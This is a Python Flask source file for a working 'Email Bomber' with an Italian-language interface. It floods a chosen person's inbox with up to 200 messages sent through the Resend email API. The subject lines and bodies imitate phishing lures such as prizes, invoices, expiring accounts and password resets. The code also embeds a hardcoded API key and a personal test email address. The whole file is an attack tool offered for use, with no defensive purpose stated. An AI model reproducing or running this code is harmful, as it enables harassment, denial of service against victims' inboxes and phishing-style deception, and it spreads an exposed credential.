from flask import Flask, jsonify, request
import os
import random
import urllib.request
import json

app = Flask(__name__)

@app.route('/')
def home():
    return '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Email Bomber</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:-apple-system,sans-serif;background:#0f0f23;color:#fff;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.container{background:#1a1a3e;border-radius:20px;padding:30px;width:100%;max-width:400px;text-align:center}
h1{font-size:28px;margin-bottom:5px}
.sub{color:#888;margin-bottom:20px;font-size:14px}
input,select{width:100%;padding:14px;border-radius:12px;border:none;background:#2a2a5e;color:#fff;font-size:16px;margin-bottom:12px;outline:none}
input::placeholder{color:#666}
.btn{width:100%;padding:16px;border-radius:12px;border:none;font-size:18px;font-weight:bold;cursor:pointer;margin-bottom:10px}
.btn-bomb{background:linear-gradient(135deg,#ff4444,#ff6600)}
.btn-test{background:linear-gradient(135deg,#00c853,#00e676)}
.status{margin-top:15px;padding:12px;border-radius:10px;font-size:14px;display:none}
.ok{background:#1b5e20;display:block}
.err{background:#b71c1c;display:block}
.counter{font-size:48px;font-weight:bold;color:#ff4444;margin:10px 0}
</style>
</head>
<body>
<div class="container">
<h1>💣 Email Bomber</h1>
<p class="sub">Riempi la casella di email</p>
<input type="email" id="email" placeholder="Email della persona">
<select id="count">
<option value="10">10 email</option>
<option value="50">50 email</option>
<option value="100">100 email</option>
<option value="200">200 email</option>
</select>
<button class="btn btn-test" onclick="test()">✅ TEST</button>
<button class="btn btn-bomb" onclick="bomb()">💣 BOMBARDA</button>
<div class="counter" id="counter"></div>
<div class="status" id="status"></div>
</div>
<script>
function show(msg,type){
var s=document.getElementById("status");
s.textContent=msg;
s.className="status "+type;
}
function count(n){
document.getElementById("counter").textContent=n;
}
function test(){
show("Test in corso...","ok");
var email=document.getElementById("email").value;
if(!email){show("Metti un email!","err");return;}
var x=new XMLHttpRequest();
x.open("POST","/send",true);
x.setRequestHeader("Content-Type","application/json");
x.send(JSON.stringify({email:email,count:1}));
x.onload=function(){
try{
var d=JSON.parse(x.responseText);
if(d.ok){show("✅ Funziona! Controlla la casella","ok");}
else{show("❌ Errore: "+d.error,"err");}
}catch(e){show("❌ Errore risposta","err");}
};
}
function bomb(){
var email=document.getElementById("email").value;
if(!email){show("Metti un email!","err");return;}
var total=parseInt(document.getElementById("count").value);
show("💣 Bombardamento...","ok");
count(0);
var sent=0;
function sendOne(){
if(sent>=total){
show("✅ FATTO! "+total+" email inviate!","ok");
return;
}
var x=new XMLHttpRequest();
x.open("POST","/send",true);
x.setRequestHeader("Content-Type","application/json");
x.send(JSON.stringify({email:email,count:1}));
x.onload=function(){
sent++;
count(sent);
sendOne();
};
}
sendOne();
}
</script>
</body>
</html>'''

@app.route('/send', methods=['POST'])
def send():
    data = request.json
    email = data.get('email', '')
    count = data.get('count', 1)

    subjects = [
        "Hai vinto un premio!",
        "Fattura n." + str(random.randint(1000, 9999)),
        "Ordine confermato #" + str(random.randint(100, 999)),
        "Account in scadenza!",
        "Nuovo messaggio da te",
        "Verifica il tuo account",
        "Offerta limitata!",
        "La tua password sta per scadere",
        "Hai una notifica",
        "Ultimo avviso!"
    ]

    bodies = [
        "Clicca qui per ritirare il premio!",
        "In allegato trovi la fattura.",
        "Il tuo ordine e stato confermato.",
        "Verifica entro 24 ore.",
        "Qualcuno ha provato ad accedere.",
        "Conferma il tuo indirizzo email.",
        "Solo per oggi!",
        "Cambia password subito.",
        "Hai 1 nuovo messaggio.",
        "L'offerta scade tra poco!"
    ]

    sent = 0
    errors = []

    for i in range(count):
        subject = random.choice(subjects)
        body = random.choice(bodies)

        try:
            url = "https://api.resend.com/emails"
            key = "re_" + "A375LUtG_EnEZdWER3CwJ3faWfMW7ZzY7"

            payload = json.dumps({
                "from": "onboarding@resend.dev",
                "to": [email],
                "subject": subject,
                "text": body
            }).encode("utf-8")

            req = urllib.request.Request(url, data=payload, headers={
                "Authorization": "Bearer " + key,
                "Content-Type": "application/json"
            })

            response = urllib.request.urlopen(req, timeout=10)
            sent += 1

        except Exception as e:
            errors.append(str(e))

    if sent > 0:
        return jsonify({"ok": True, "sent": sent, "errors": errors[:3]})
    else:
        return jsonify({"ok": False, "error": errors[0] if errors else "Errore sconosciuto"})

@app.route('/test')
def test():
    try:
        url = "https://api.resend.com/emails"
        key = "re_" + "A375LUtG_EnEZdWER3CwJ3faWfMW7ZzY7"

        payload = json.dumps({
            "from": "onboarding@resend.dev",
            "to": ["jjbbbvc567@gmail.com"],
            "subject": "Test Bomber",
            "text": "Email Bomber funziona!"
        }).encode("utf-8")

        req = urllib.request.Request(url, data=payload, headers={
            "Authorization": "Bearer " + key,
            "Content-Type": "application/json"
        })

        response = urllib.request.urlopen(req, timeout=10)
        result = json.loads(response.read().decode())
        return jsonify({"ok": True, "message": "Email inviata!", "detail": result})

    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})

port = int(os.environ.get("PORT", 10000))
app.run(host="0.0.0.0", port=port)